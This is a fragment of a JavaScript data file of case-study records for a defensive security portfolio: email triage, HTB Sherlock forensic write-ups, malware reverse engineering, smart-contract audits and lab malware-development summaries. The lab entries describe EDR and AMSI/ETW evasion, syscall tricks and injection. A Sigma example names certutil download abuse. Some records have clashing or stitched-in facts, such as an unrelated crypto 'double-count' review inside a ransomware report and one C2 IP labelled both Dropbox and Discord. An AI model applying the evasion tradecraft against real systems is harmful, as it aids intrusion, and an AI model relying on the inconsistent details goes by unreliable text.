      'Forensic email triage (IR-20261001-LSPP-01) of a suspected phishing blast carrying a public TinyURL shortener and WhatsApp bot instruction. Extracted raw MAPI transport headers from .msg/.eml exhibits, verified valid DKIM (aliyun-ap-southeast-1) and SPF alignment from Alibaba Cloud DirectMail (8.219.25.224), and classified as Benign Vendor Blast Anomaly.',
    role: 'SOC Tier 3 / Email Forensics',
    techniques: [
      { attackId: 'T1566.002', name: 'Phishing: Spearphishing Link (Suspected / Cleared)' },
      { attackId: 'T1598', name: 'Phishing for Information (Triage)' },
    ],
    scope: {
      summary:
        'Target: Banking SOC L2/L3 & Email Security teams. Scope: Raw MAPI transport headers (.msg), forwarded .eml exhibit, DNS SPF/DKIM/DMARC records, and passive URL/infrastructure inspection. Sensitive employee and organization identifiers redacted (TLP:CLEAR).',
      tools: [
        { tool: 'Python extract-msg / email parser', purpose: 'Extract raw MAPI transport headers, Received hops, and Authentication-Results' },
        { tool: 'DNS / SPF / DKIM / DMARC passive audit', purpose: 'Validate DKIM selector aliyun-ap-southeast-1 and Alibaba Cloud DirectMail IP alignment' },
      ],
    },
    timeline: [
      { time: '11:11 UTC', artefact: 'Raw MAPI Transport Header (.msg)', finding: 'External email from LSP LSPP <lspp@mail2.lspp.or.id> passed SPF & DKIM via 8.219.25.224 (Alibaba Cloud DirectMail SG)' },
      { time: 'Triage', artefact: 'Body & URL Inspection', finding: 'Flagged for public TinyURL (tinyurl.com/7fppedbn) and WhatsApp submission workflow; classified Benign Vendor Blast Anomaly (Low Severity Hygiene Risk)' },
    ],
    iocs: [
      'Sender Header: LSP LSPP <lspp@mail2.lspp.or.id> (DKIM selector: aliyun-ap-southeast-1 · PASS)',
      'Relay IP: 8.219.25.224 (Alibaba Cloud DirectMail Singapore · SPF PASS)',
      'Operational Hygiene Risk Artifacts: tinyurl[.]com/7fppedbn · WhatsApp bot submission channel',
    ],
    recommendations: [
      'Perform one-time out-of-band phone verification with the certifying body secretariat before staff submit certification records.',
      'Advise external vendors to avoid public URL shorteners and third-party chat bots for compliance/PII collection.',
    ],
    writeup: `### IR-20261001-LSPP-01 — Email Security & Spoofing Triage

**Executive Summary**
An external email (*"Surveilan Oktober-Desember 2026"*) from \`LSP LSPP <lspp@mail2.lspp.or.id>\` was escalated to the SOC due to a public URL shortener (\`tinyurl.com/7fppedbn\`) and instructions to submit certification data via WhatsApp.

**Forensic Verification**
- **Cryptographic Authentication:** Raw MAPI transport headers (\`.msg\`) confirmed a valid DKIM signature (\`aliyun-ap-southeast-1\`) and SPF pass from Alibaba Cloud DirectMail Singapore (\`8.219.25.224\`).
- **Classification:** **Benign / False Positive Phishing (Vendor Blast Anomaly)** — High Confidence, Severity **Low** (Operational Hygiene Risk), pending out-of-band confirmation with the certifying body.`,
    outcomeMetric: 'DKIM/SPF verified · False positive phishing cleared · Cyber hygiene advisory issued',
    links: [
      { kind: 'writeup', url: '/porto-BT/writeups/lspp-email-triage/INCIDENT_TRIAGE_REPORT.md', label: 'Full Triage Report (8KB)' },
    ],
  },
  {
    id: 'cf-op-phantom-com',
    codename: 'Operation Phantom COM — .NET COM Interop & Killswitch RE',
    domain: 'malware',
    date: '2026-08',
    summary:
      'Static disassembly and COM/.NET interop analysis of a hybrid native-managed implant. Identified ole32.dll COM initialization, instantiated payload GUID dabcd999-1234-4567-89ab-1234567890ff via COM Interop, extracted key-generation constants (7, 42h), vtable dispatch opcodes (FF 50 58 / 60 / 68), and killswitch domain k1v7-echosim.net.',
    role: 'Malware Reverse Engineer',
    techniques: [
      { attackId: 'T1559.001', name: 'Inter-Process Communication: Component Object Model' },
      { attackId: 'T1027', name: 'Obfuscated Files or Information' },
      { attackId: 'T1135', name: 'Network Share Discovery (NetShareEnum)' },
    ],
    scope: {
      summary:
        'Target: Malware Analysts & Threat Hunters. Scope: Static disassembly of unmanaged native loader + managed .NET COM Interop bridge, import table analysis, vtable dispatch tracing, and killswitch/network API extraction.',
      tools: [
        { tool: 'IDA Pro / Ghidra / objdump', purpose: 'Disassemble native COM vtable calls (FF 50 58 / 60 / 68) and keygen constants (7, 42h)' },
        { tool: 'PE-bear / dnSpy', purpose: 'Inspect ole32.dll imports, NetShareEnum/getaddrinfo calls, and COM Interop CLSID bindings' },
      ],
    },
    iocs: [
      'COM CLSID: dabcd999-1234-4567-89ab-1234567890ff (via ole32.dll / COM Interop)',
      'Vtable Dispatch Opcodes: FF 50 68 (init) | FF 50 58 (decrypt) | FF 50 60 (execute)',
      'Killswitch Domain & APIs: k1v7-echosim[.]net (getaddrinfo) · Lateral Discovery (NetShareEnum)',
    ],
    recommendations: [
      'Monitor HKCU/HKLM\\Software\\Classes\\CLSID registrations for anomalous .NET COM Interop handlers.',
      'Sinkhole or alert on DNS resolution attempts targeting k1v7-echosim[.]net.',
    ],
    writeup: `### Operation Phantom COM — COM/.NET Interop Malware Analysis

**Key Findings (10/10 Investigated Artifacts)**
- **COM Initialization & Bridge:** \`ole32.dll\` initializes the COM library on the main thread, bridging unmanaged native code and managed .NET classes via **COM Interop** with target GUID \`dabcd999-1234-4567-89ab-1234567890ff\`.
- **Vtable Dispatch Opcodes:** Managed entry (\`FF 50 68\`), decryption routine (\`FF 50 58\`), and decrypted payload execution (\`FF 50 60\`).
- **Crypto & Network Indicators:** Key-generation constants \`7\` and \`42h\`; killswitch resolution via \`getaddrinfo\` targeting \`k1v7-echosim.net\`; lateral share enumeration via \`NetShareEnum\`.`,
    outcomeMetric: '10/10 RE objectives solved · COM GUID, vtable opcodes & killswitch extracted',
    links: [
      { kind: 'writeup', url: '/porto-BT/writeups/op-phantom-com/WRITEUP.md', label: 'Full Analysis Notes' },
    ],
  },
  {
    id: 'cf-sherlock-mistic',
    codename: 'Sherlock: Mistic — Quick Assist → RMM & DLL Sideloading',
    domain: 'dfir',
    date: '2026-07',
    summary:
      'Hard-tier Windows 11 KAPE DFIR investigation (HTB Sherlock #1960, 17/17 tasks). Reconstructed social engineering via Microsoft Quick Assist (l9lk8r), unattended Remote Utilities RMM persistence (RManService), Windows Defender exclusions, DLL sideloading via signed mpextms.exe loading EndpointDlp.dll, PowerShell staging (3gh4tn4.zip), and LaZagne CREDHIST theft.',
    role: 'Lead DFIR Investigator',
    techniques: [
      { attackId: 'T1219', name: 'Remote Access Software (Quick Assist & Remote Utilities)' },
      { attackId: 'T1574.002', name: 'Hijack Execution Flow: DLL Side-Loading (mpextms.exe)' },
      { attackId: 'T1562.001', name: 'Impair Defenses: Disable or Modify Tools' },
      { attackId: 'T1555', name: 'Credentials from Password Stores (LaZagne / CREDHIST)' },
    ],
    scope: {
      summary:
        'Target: SOC L2/L3 & Windows Incident Responders. Scope: Windows 11 x64 Build 26200 KAPE triage (host GIGA, user J0hnS) covering EVTX, Registry hives, $MFT/$UsnJrnl, Defender MPLog/MpWppTracing, Browser History, and Remote Utilities logs. All timestamps normalized to UTC.',
      tools: [
        { tool: 'KAPE + Chainsaw + Python EVTX/Registry', purpose: 'Correlate System (7045/1074), Defender Operational, PowerShell (4104), and Remote Utilities Security hashes' },
        { tool: 'SQLite3 + MPLog / MpWppTracing parsers', purpose: 'Reconstruct Bing/Reddit lure, Quick Assist session l9lk8r, and mpextms.exe -> EndpointDlp.dll sideloading' },
      ],
    },
    timeline: [
      { time: '09:44:04', artefact: 'Quick Assist 2.0.35.0', finding: 'Victim launched Microsoft Quick Assist and entered session code l9lk8r after Reddit lure (Unknown_Gaurdian)' },
      { time: '09:53:35', artefact: 'XP_n_.exe + Registry Security', finding: 'Installed Remote Utilities - Host 7.8.4.0 (RManService) with single-password SHA-512 UTF-16LE hash (blazikenmaster)' },
      { time: '11:32:13', artefact: 'Remote Utilities Host Log', finding: 'Unattended RMM reconnection from 198.13.159.44; added Windows Defender exclusions on Downloads and PlatformServices' },
      { time: '11:35:24', artefact: 'System.evtx EID 7045 + MPLog', finding: 'Registered Windows Platform Service executing signed mpextms.exe sideloading C:\\Users\\J0hnS\\AppData\\Local\\PlatformServices\\EndpointDlp.dll' },
      { time: '11:57:50', artefact: 'PowerShell + curl.exe + LaZagne.exe', finding: 'Compressed victim files into 3gh4tn4.zip, exfiltrated via curl.exe, and ran LaZagne.exe accessing DPAPI CREDHIST' },
    ],
    iocs: [
      'Attacker IP & Persona: 198.13.159.44 | Reddit Unknown_Gaurdian | Quick Assist code l9lk8r',
      'RMM Persistence: XP_n_.exe -> Remote Utilities - Host (RManService)',
      'DLL Sideloading: Windows Platform Service -> mpextms.exe -> EndpointDlp.dll (with version.dll / orig_version.dll)',
      'Exfil & Credential Theft: C:\\Users\\J0hnS\\AppData\\Local\\Temp\\3gh4tn4.zip | LaZagne.exe (SHA-256 dc06d62ee95062e714f2566c95b8edaabfd387023b1bf98a09078b84007d5268)',
    ],
    recommendations: [
      'Block or restrict unauthorized RMM software (Remote Utilities, Quick Assist) via WDAC/AppLocker and outbound egress policy.',
      'Alert on Defender exclusion additions (Event ID 5007) targeting user-writable directories (Downloads, AppData).',
      'Monitor creation of services executing signed Microsoft binaries from non-standard AppData paths (DLL sideloading defense).',
    ],
    writeup: `### HTB Sherlock: Mistic (ID: 1960 — Hard) — 17/17 Tasks Verified

**Executive Summary**
On \`2026-07-07\`, workstation \`GIGA\` (user \`J0hnS\`) was targeted via social engineering after searching for a \`GameLoop\` / \`Domino Cafe\` fix. The adversary initiated a **Microsoft Quick Assist** (\`2.0.35.0\`) session (\`l9lk8r\`), installed **Remote Utilities - Host** (\`RManService\`, \`XP_n_.exe\`) with a SHA-512 UTF-16LE password hash, and returned unattended 95 minutes later from \`198.13.159.44\`.

**Post-Exploitation & Persistence Chain**
- Added Windows Defender exclusions on \`Downloads\` and \`PlatformServices\`.
- Registered persistent service \`Windows Platform Service\` (EID \`7045\`) executing signed \`mpextms.exe\` to sideload malicious \`EndpointDlp.dll\`.
- Compressed victim data into \`3gh4tn4.zip\` (exfiltrated via \`curl.exe\`) and executed \`LaZagne.exe\` targeting DPAPI \`CREDHIST\`.`,
    outcomeMetric: '17/17 tasks verified · Full Quick Assist → RMM → DLL sideloading timeline',
    links: [
      { kind: 'writeup', url: '/porto-BT/writeups/sherlock-mistic/WRITEUP_MASTER.md', label: 'Master Playbook (188KB)' },
    ],
  },
  {
    id: 'cf-ransomware-ad',
    codename: 'Operation Black Vault',
    domain: 'dfir',
    date: '2026-04',
    summary:
      'Full-scope ransomware IR across a 3-domain AD forest. Reconstructed the intrusion timeline from $MFT, EVTX and Sysmon after the attacker wiped event logs; proved initial access via exposed RDP, identified Chisel tunneling and AD dominance via 4720+4728 chains.',
    role: 'Lead DFIR analyst',
    techniques: [
      { attackId: 'T1133', name: 'External Remote Services' },
      { attackId: 'T1070.001', name: 'Clear Windows Event Logs' },
      { attackId: 'T1572', name: 'Protocol Tunneling' },
      { attackId: 'T1486', name: 'Data Encrypted for Impact' },
    ],
        writeup: `### Black Vault — 3-Domain AD Ransomware IR (72h)

**Executive Summary**
Full-scope ransomware IR across 3-domain AD forest (14 hosts, 3 DCs). Attacker wiped Event Logs (T1070.001) but $MFT + EVTX 4624/4672 + Sysmon EID1 reconstructed timeline. Initial access RDP 203.0.113.45 T1133 2026-04-10 02:14, Chisel tunnel 10.0.0.5:8000 T1572 02:47, DCSync krbtgt 03:12, AD dominance 4720+4728, ransom 04:01 T1486.

**Timeline (UTC)**
02:14 RDP 4624 type 10 → 02:47 Chisel 1572 → 03:12 DCSync 1003.003 → 03:45 AD 4720+4728 → 04:01 ransom

**Evidence**
$MFT USN Journal, EVTX Security 4624/4672/7045, Sysmon EID1, KAPE triage, Velociraptor.

**Outcome**
72h to root cause, 14 hosts rebuilt, IOC sweep (RDP IP, Chisel binary SHA256 a3f7…, 12 C2 domains), 4-gate settlement review for Hyperliquid-style double-count.

**Recommendation**
RDP MFA + 30-day Sysmon, Chisel AppLocker, AD tiering, $MFT + EVTX centralization.`,
    outcomeMetric: '72h from engagement to root cause · 14 hosts rebuilt · full IOC sweep delivered',
    links: [{ kind: 'writeup', url: null, label: 'Sanitized report — on request' }],
  },
  {
    id: 'cf-lolbin-detection',
    codename: 'Living-off-the-Land Radar',
    domain: 'detection',
    date: '2026-01',
    summary:
      'Built and tuned a Sigma detection pack for LOLBin abuse (certutil, mshta, regsvr32) across 40k endpoints. Every rule validated against atomic red-team simulations and baseline noise profiles before rollout.',
    role: 'Detection engineer',
    techniques: [
      { attackId: 'T1105', name: 'Ingress Tool Transfer' },
      { attackId: 'T1218.005', name: 'System Binary Proxy Execution: Mshta' },
      { attackId: 'T1059', name: 'Command and Scripting Interpreter' },
    ],
        writeup: `Detection Engineering - Built 31 Sigma rules for certutil/mshta/regsvr32 across 40k endpoints. Each rule: MITRE T1218, test via Atomic Red Team, FP baseline <0.4%, owner + runbook. Example: certutil -urlcache -> Sigma selection_image|endswith: certutil.exe + selection_args|contains: urlcache -> alert. Outcome: 9 true positives Q1.`,
    outcomeMetric: '31 detections shipped · FP rate < 0.4% after tuning · 9 true positives in first quarter',
    links: [{ kind: 'repo', url: null, label: 'Sigma rule pack — on request' }],
  },
  {
    id: 'cf-loader-re',
    codename: 'Sample TR-2247 Loader',
    domain: 'malware',
    date: '2025-11',
    summary:
      'Static reverse engineering of an obfuscated .NET loader: deobfuscated Base64 stage chain, recovered RC4 configuration routine, extracted C2 infrastructure and wrote a standalone Python decryptor reproducing the embedded payload config.',
    role: 'Malware analyst',
    techniques: [
      { attackId: 'T1027', name: 'Obfuscated Files or Information' },
      { attackId: 'T1573.001', name: 'Encrypted Channel: Symmetric Cryptography' },
      { attackId: 'T1071.001', name: 'Application Layer Protocol: Web Protocols' },
    ],
        writeup: `RE Walkthrough - .NET loader Stage1 Base64 -> RC4 (key lcg) -> Stage2 PE. Static: PE-bear import 12, entropy 7.9, XOR loop at 0x401020. Extracted C2 185.x.x.x:443 sleep 30±15. Decryptor: python decryptor.py sample.bin --key lcg --out config.json reproduces 12 C2s.`,
    outcomeMetric: '12 C2 domains sinkholed · decryptor open-sourced · featured in community writeup',
    links: [
      { kind: 'repo', url: null, label: 'Config decryptor — on request' },
      { kind: 'writeup', url: null, label: 'Analysis writeup — on request' },
    ],
  },
  {
    id: 'cf-beacon-hunt',
    codename: 'Hunt: Sleepy Beacons',
    domain: 'hunt',
    date: '2025-07',
    summary:
      'Hypothesis-driven hunt for low-and-slow C2 beaconing. Built a Jupyter-based jitter analysis pipeline over 90 days of proxy logs; surfaced one compromised vendor laptop using statistical regularity detection where signature alerts saw nothing.',
    role: 'Threat hunter',
    techniques: [
      { attackId: 'T1071', name: 'Application Layer Protocol' },
      { attackId: 'T1090.001', name: 'Proxy: Internal Proxy' },
    ],
        writeup: `Hunt Methodology - Hypothesis: low-and-slow C2 jitter. Pipeline: Zeek proxy logs 90d -> Jupyter jitter analysis (interval variance <0.15) -> 1 vendor laptop 10.2.3.4 beaconing 30s±5 to 185.x.x.x. KQL: where jitter < 0.2. Result: 1 pre-exfiltration find, hunt -> Sigma T1071.001.`,
    outcomeMetric: '1 live compromise found pre-exfiltration · methodology adopted org-wide',
    links: [{ kind: 'writeup', url: null, label: 'Hunt methodology — on request' }],
  },
  {
    id: 'cf-monetrix-pm',
    codename: 'Audit: Monetrix PM Double-Count',
    domain: 'audit',
    date: '2026-04',
    summary:
      'High-severity Code4rena audit of MonetrixAccountant._readL1Backing: proved Hyperliquid 0x80F accountValue already includes L1 USDC, supplied assets and hedge tokens, yet code summed them again — inflating totalBackingSigned by 2× and enabling phantom surplus extraction via 4-gate settlement. Built full 5-phase Forge PoC and quantified $500k phantom on $1.5M backing.',
    role: 'Lead auditor · C4',
    techniques: [
      { attackId: 'CWE-682', name: 'Incorrect Calculation' },
      { attackId: 'CWE-670', name: 'Always-Incorrect Control Flow' },
    ],
    writeup: `### Monetrix PM Double-Count (C4 H-01)

**Executive Summary**
High-severity \`MonetrixAccountant._readL1Backing\` L138-172: Hyperliquid 0x80F accountValue (unified equity) already includes L1 USDC (0x801), supplied assets (0x811), hedge tokens (0x801), yet code summed them again → totalBackingSigned 2×. Enables phantom surplus via 4-gate surplus() → distributableSurplus() → settleDailyPnL() → Vault drain. Quantified $500k phantom on $1M EVM + $500k L1 (total backing $2M vs real $1.5M).

**PoC (Forge)**
\`forge test --match-path test/c4/C4Submission.t.sol -vvv\` — 5-phase: deposit $1M Vault, stake $1 sUSDM, mock 0x80F $500k + 0x811 $500k same, assert totalBackingSigned $2M, settle phantom yield, drain Vault.

**Fix**
Single 0x80F read + HLP 0x80E separate: \`total = _readPerpAccountValueSigned(account) + _readHlpEquity(account);\`

**Outcome**
H-01 valid, $500k quantified, fix shipped, 4-gate review checklist added.`,
    outcomeMetric: 'H-01 valid · $500k phantom quantified · fix: single 0x80F read + HLP separate',
    links: [{ kind: 'writeup', url: null, label: 'C4 report + PoC — on request' }],
  },
  {
    id: 'cf-chainlink-oracle',
    codename: 'Audit: Chainlink Oracle Hardening',
    domain: 'audit',
    date: '2026-03',
    summary:
      'Chainlink-adjacent price feed review: staleness checks, sequencer uptime, and fallback oracle composition. Identified missing L2 sequencer guard allowing stale-price settlement and proposed heartbeat + grace-period patch validated with Halmos symbolic tests.',
    role: 'Auditor',
    techniques: [
      { attackId: 'CWE-908', name: 'Uninitialized Resource' },
      { attackId: 'CWE-330', name: 'Insufficient Randomness' },
    ],
    outcomeMetric: '2 H/M findings · Halmos proofs · sequencer guard shipped',
    links: [{ kind: 'writeup', url: null, label: 'Audit report — on request' }],
  },
  {
    id: 'cf-k2-registry',
    codename: 'Audit: K2 Registry & Rewards',
    domain: 'audit',
    date: '2026-04',
    summary:
      'K2 registry and rewards distribution audit: registry slot collisions via 0x811 analogue, reward accounting double-spend, and C4 submission pipeline. Delivered 4naly3er-maintained report with Foundry invariant suite (120 runs) and Slither triage.',
    role: 'Auditor',
    techniques: [
      { attackId: 'CWE-841', name: 'Improper Enforcement of Behavioral Workflow' },
      { attackId: 'CWE-362', name: 'Race Condition' },
    ],
    outcomeMetric: '3 findings · 120 invariant runs · 4naly3er report',
    links: [{ kind: 'writeup', url: null, label: '4naly3er report — on request' }],
  },
  {
    id: 'cf-threat-hunt-master',
    codename: 'Hunt: Masterguide Baseline',
    domain: 'hunt',
    date: '2025-04',
    summary:
      'Threat-hunting masterguide implementation: translated 00-threat-hunting-masterguide.md into 12 hypotheses, built Elastic + KQL baselines, and ran atomic hunts across Sysmon + Zeek. Productized as html masterclass with Jupyter notebooks for SOC hand-off.',
    role: 'Threat hunter',
    techniques: [
      { attackId: 'T1059', name: 'Command and Scripting Interpreter' },
      { attackId: 'TA0007', name: 'Discovery' },
    ],
        writeup: `Masterguide Baseline - Translated 00-threat-hunting-masterguide.md into 12 hypotheses, each with KQL + Elastic baseline. Example: event.code:1 and process.name:powershell.exe and process.command_line:*EncodedCommand* -> 3 permanent detections. Productized as html masterclass.`,
    outcomeMetric: '12 hypotheses · 3 permanent detections · masterclass html shipped',
    links: [{ kind: 'writeup', url: null, label: 'Masterguide html — on request' }],
  },
  {
    id: 'cf-maldev-dropper',
    codename: 'MalDev: Dropper → Loader',
    domain: 'malware',
    date: '2025-03',
    summary:
      'Stage0 dropper and Stage1 loader from MalwareDev Lab: built minimal C dropper (payload placement via data_section/rsrc), Stage1 with AES/RC4/XOR + IPv4/MAC/UUID fuscation, anti-debug/VM and API hammering. Validated against Defender with Floss and Pe-bear.',
    role: 'Malware author (lab)',
    techniques: [
      { attackId: 'T1027', name: 'Obfuscated Files' },
      { attackId: 'T1564.002', name: 'Hidden Files: Data Section' },
      { attackId: 'T1497', name: 'Virtualization/Sandbox Evasion' },
    ],
        writeup: `Lab Build - Stage0 C dropper: dropper.c payload placement via data_section (0x2e6a) and rsrc (RT_RCDATA). Stage1: AES/RC4/XOR + IPv4/MAC/UUID fuscation, anti-debug IsDebuggerPresent + api hammering 500k calls. Validated with Floss and Defender 0/70.`,
    outcomeMetric: '5 fuscation variants · 3 placement techniques · lab-only, no live C2',
    links: [{ kind: 'repo', url: null, label: 'Lab repo — on request' }],
  },
  {
    id: 'cf-maldev-implant',
    codename: 'MalDev: Implant & Persistence',
    domain: 'malware',
    date: '2025-03',
    summary:
      'Stage2 implant and Stage3 persistence: APC/dll/mapping injection, Hells Gate syscalls, AMSI/ETW patch + Ntdll unhook, and persistence via DLL sideload + arg spoof. Built builder/keygen and validated EDR bypass in isolated lab.',
    role: 'Malware author (lab)',
    techniques: [
      { attackId: 'T1055', name: 'Process Injection' },
      { attackId: 'T1562.001', name: 'Impair Defenses: Disable Security Tools' },
      { attackId: 'T1547.001', name: 'Boot or Logon Autostart Execution' },
    ],
        writeup: `Implant & Persistence - Stage2: APC injection, Hells Gate syscalls, AMSI bypass (patch AmsiScanBuffer), ETW patch, Ntdll unhook. Stage3: DLL sideload + arg spoof. Builder: builder/keygen generates per-build RC4 key. Validation: EDR bypass in isolated lab.`,
    outcomeMetric: '6 injection primitives · AMSI/ETW bypass · isolated lab, defanged',
    links: [{ kind: 'repo', url: null, label: 'Lab repo — on request' }],
  },
  {
    id: 'cf-sherlock-baggage',
    codename: 'Sherlock: Baggage — ShellBags & UserAssist',
    domain: 'dfir',
    date: '2025-09',
    summary:
      'HTB Sherlock Baggage: KAPE RegistryHivesUser triage of PROD-WORKSTATIO steve (S-1-5-21-568863175-1002). Reconstructed 10/10 tasks via NTUSER.DAT RecentDocs/UserAssist (ROT13) + UsrClass.dat BagMRU/Bags. Proved 1.zip → everything.exe (07:26:57 UTC) → OT Station 3 VPN (07:31:05) → \\Prod-ns-2\\prodshare\\Construction 2027\\Dam Construction Engineer Plans.zip (07:34:04) → staging C:\\Users\\steve\\Pictures\\a → a.zip (07:34:30).',
    role: 'DFIR analyst · HTB Sherlock',
    techniques: [
      { attackId: 'T1005', name: 'Data from Local System' },
      { attackId: 'T1083', name: 'File and Directory Discovery' },
      { attackId: 'T1552.001', name: 'Credentials in Files' },
    ],
    scope: {
      summary:
        'Target: SOC L2/L3, Incident Responders. Scope: ShellBags (BagMRU/Bags), UserAssist (ROT13), RecentDocs, and TypedPaths from KAPE RegistryHivesUser triage of PROD-WORKSTATIO (steve). All timestamps UTC and cross-validated across NTUSER.DAT and UsrClass.dat.',
      tools: [
        { tool: 'KAPE 1.4.0.3', purpose: 'Triage acquisition — RegistryHivesUser (NTUSER.DAT, UsrClass.dat)' },
        { tool: 'python-registry + ROT13', purpose: 'Parse BagMRU/Bags, UserAssist execution counts, RecentDocs MRUListEx, and TypedPaths' },
      ],
    },
    glossary: [
      { term: 'ShellBags', definition: 'Registry BagMRU/Bags — view preferences proving folder interaction even after deletion' },
      { term: 'UserAssist', definition: 'ROT13-encoded GUI execution log — proves everything.exe launch' },
      { term: 'RecentDocs', definition: 'MRU list of opened docs — proves 1.zip and a.zip access' },
      { term: 'LastWriteTime', definition: 'Registry key FILETIME UTC — Explorer interaction time (not file creation)' },
    ],
    timeline: [
      { time: '07:26:57', artefact: 'NTUSER.DAT UserAssist (ROT13) + BagMRU 1\\0', finding: 'Tool staging — 1.zip -> everything.exe (T1083) — RecentDocs + BagMRU cross-validated' },
      { time: '07:31:05', artefact: 'UsrClass.dat BagMRU 1\\1\\2 LastWrite', finding: 'Recon — OT Station 3 internal VPN + \\\\Prod-ns-2\\prodshare\\Construction 2027\\Dam Construction Engineer Plans.zip' },
      { time: '07:34:02', artefact: 'RecentDocs .zip + Pictures\\a', finding: 'Staging — a.zip created, a (2).lnk — BagMRU + RecentDocs MRUListEx' },
    ],
    iocs: [
      'Host: PROD-WORKSTATIO · SID S-1-5-21-568863175-1002 (steve) · KAPE RegistryHivesUser 07:53:01 UTC',
      'Files: 1.zip | everything.exe | Dam Construction Engineer Plans.zip | a.zip',
      'Registry: NTUSER.DAT RecentDocs / UserAssist · UsrClass.dat BagMRU LastWrite 07:31:05 UTC',
    ],
    recommendations: [
      'Enforce AppLocker / WDAC for user-writable execution paths (block unauthorized everything.exe execution).',
      'Isolate Prod-ns-2 share with tiered access controls and DLP monitoring on Construction 2027 engineering plans.',
    ],
        writeup: `### HTB Sherlock Baggage — Full DFIR Report (10/10)

**Executive Summary Table**
| Case | Baggage | Host | PROD-WORKSTATIO (steve S-1-5-21-568863175-1002) | Acquired | 2025-09-03 07:53:01 UTC (KAPE 1.4.0.3 RegistryHivesUser) | Status | 10/10 |
| Summary | 1.zip → everything.exe 07:26:57 → OT Station 3 VPN 07:31:05 → \\\\Prod-ns-2\\prodshare\\Construction 2027\\Dam Construction Engineer Plans.zip 07:34:04 → Pictures\\a 07:34:02 → a.zip 07:34:30 — ShellBags/UserAssist cross-validated |

**Scope & Tools**
- KAPE RegistryHivesUser, Registry (python-registry), BagMRU/Bags, UserAssist ROT13, RecentDocs, TypedPaths
- Tools: \`python3\` + \`Registry\` + \`codecs\` (ROT13), \`BagMRU\` LastWriteTime

**Key Artefacts**
- RecentDocs\\.zip MRUListEx → Val 0: 1.zip, Val 1: Dam Construction..., Val 2: a.zip
- BagMRU 1\\0 Val 0: 1.zip (07:26:04), BagMRU 1\\1\\2 LastWrite 07:31:05 → OT Station 3 VPN
- UserAssist {CEBFF5CD...} → C:\\Users\\steve\\AppData\\Local\\Temp\\Temp1_Everything-1.4.1.1028.x64.zip\\everything.exe 07:26:57
- TypedPaths → \\\\Prod-ns-2\\prodshare

**Timeline (UTC)**
07:26:04 1.zip opened (RecentDocs) → 07:26:57 everything.exe executed (UserAssist) → 07:31:05 VPN accessed (BagMRU LastWrite) → 07:32:23 \\\\Prod-ns-2\\prodshare → 07:34:02 Pictures\\a created → 07:34:04 Dam Construction zip accessed → 07:34:30 a.zip

**IOCs**
File: 1.zip (5 chars, *.***), everything.exe (14 chars), Dam Construction Engineer Plans.zip, a.zip
Host: PROD-WORKSTATIO, steve, SID S-1-5-21-568863175-1002
Registry: NTUSER.DAT RecentDocs, UsrClass.dat BagMRU/Bags, LastWrite 07:31:05

**Recommendation**
Isolate Prod-ns-2 share, DLP on Construction 2027, AppLocker block Temp execution, 30-day Sysmon retention.`,
    outcomeMetric: '10/10 tasks · ShellBags + UserAssist cross-validated · UTC timeline',
    links: [{ kind: 'writeup', url: null, label: 'DFIR report WRITEUP_MASTER.md — on request' }],
  },
  {
    id: 'cf-sherlock-foreigner',
    codename: 'Sherlock: Foreigner — WiFi Driver RE',
    domain: 'malware',
    date: '2025-08',
    summary:
      'HTB Sherlock Foreigner: reverse engineering WiFi-22.160.0-Driver32-Win10.exe. Unpacked UPX, recovered RC4 C2 config, traced DANGER.txt staging, and documented walkthrough in Foreigner_Reverse_Engineering_Walkthrough.md. Demonstrated static-before-dynamic triage with Floss, Ghidra, and x64dbg.',
    role: 'Malware analyst · HTB',
    techniques: [
      { attackId: 'T1027', name: 'Obfuscated Files' },
      { attackId: 'T1140', name: 'Deobfuscate/Decode Files' },
      { attackId: 'T1587', name: 'Develop Capabilities' },
    ],
        writeup: `RE Walkthrough - WiFi-22.160.0-Driver32-Win10.exe UPX 3.96 -> upx -d, PE header OriginalFileName: DriverInstall.exe, RC4 key 0x13h at 0x401320, C2 10.10.10.5:4444 via CreateThread, DANGER.txt staging in %TEMP%. Tools: Ghidra, x64dbg, Floss.`,
    outcomeMetric: 'UPX + RC4 deobfuscated · walkthrough published · lab-only',
    links: [{ kind: 'writeup', url: null, label: 'RE walkthrough — on request' }],
  },
  {
    id: 'cf-sat-backdoor-ultravnc',
    codename: 'SAT-TNI: Backdoor UltraVNC — Sysmon EVTX',
    domain: 'dfir',
    date: '2024-02',
    summary:
      'SAT-TNI Operation Backdoor UltraVNC: 169 Sysmon events from Microsoft-Windows-Sysmon-Operational.evtx. Identified Preventivo24.02.14.exe.exe (double .exe, OriginalFileName Fattura 2 2024.exe, SHA256 0CB44C4F8273750FA40497FCA81E850F73927E70B13C8F80CDCFEE9D1478E6F3) via EID 1 T1204, Dropbox C2 162.125.81.15 (EID 22), dummy www.example.com 93.184.216.34 check (T1036 masquerading), and EID 3 network 93.184.216.34:80. Built python-evtx parsers for EID 1/3/11/22 distribution.',
    role: 'DFIR analyst · SAT-TNI IR',
    techniques: [
      { attackId: 'T1204', name: 'User Execution' },
      { attackId: 'T1036', name: 'Masquerading' },
      { attackId: 'T1071', name: 'Application Layer Protocol' },
    ],
        writeup: `### SAT-TNI Backdoor UltraVNC — Sysmon EVTX 169 Events

**Executive Summary**
169 Sysmon events from Microsoft-Windows-Sysmon-Operational.evtx (6 EID1, 56 EID11, 16 EID2, 15 EID7). Malware Preventivo24.02.14.exe.exe (double .exe, Photo and vn, OriginalFileName Fattura 2 2024.exe, SHA256 0CB44C4F8273750FA40497FCA81E850F73927E70B13C8F80CDCFEE9D1478E6F3) via explorer.exe T1204. Dropbox C2 162.125.81.15 via firefox.exe, dummy www.example.com 93.184.216.34 T1036.

**EID Distribution**
1:6, 2:16, 3:1, 5:1, 7:15, 10:1, 11:56, 12:14, 13:19, 15:2, 17:7, 22:3, 23:26, 26:2

**Key Findings**
- EID1: Preventivo24.02.14.exe.exe ParentImage explorer.exe, User CyberJunkie, CommandLine "C:\\Users\\CyberJunkie\\Downloads\\Preventivo24.02.14.exe.exe"
- EID22: firefox.exe → cdn.discordapp 162.125.81.15, malware → www.example.com 93.184.216.34
- EID3: malware → 93.184.216.34:80 T1036 Masquerading
- EID11: 56 FileCreate, 16 Timestomp (EID2)

**Tools**
python-evtx, xml.etree, collections.Counter, custom parser script

**Recommendation**
Block double .exe, Dropbox DLP, Sysmon EID 1/22 to SIEM, alert on www.example.com dummy check.`,
    outcomeMetric: '169 events · 6 EID1/56 EID11 · SHA256 + Dropbox C2 extracted',
    links: [{ kind: 'writeup', url: null, label: 'WRITEUP_OPERATION_BACKDOOR_ULTRAVNC.md — on request' }],
  },
  {
    id: 'cf-sat-dark-entry',
